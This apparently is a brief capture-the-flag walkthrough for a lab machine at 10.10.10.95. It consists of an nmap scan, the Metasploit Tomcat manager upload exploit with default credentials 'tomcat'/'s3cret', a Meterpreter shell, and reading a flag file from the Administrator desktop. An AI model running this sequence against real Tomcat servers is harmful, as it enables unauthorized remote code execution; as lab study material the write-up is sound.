Nmap -sV 10.10.10.95 -Pn

Metasploit
Msfconsole> use exploit/multi/http/tomcat_mgr_upload
Set RHOSTS
Set LPORT
Set HttpPassword
Set HttpUsername

Username tomcat
Password s3cret

Meterpreter > shell

Cd c:\ Users\Administrator\Desktop\flags
Type "2 for the price of 1.txt"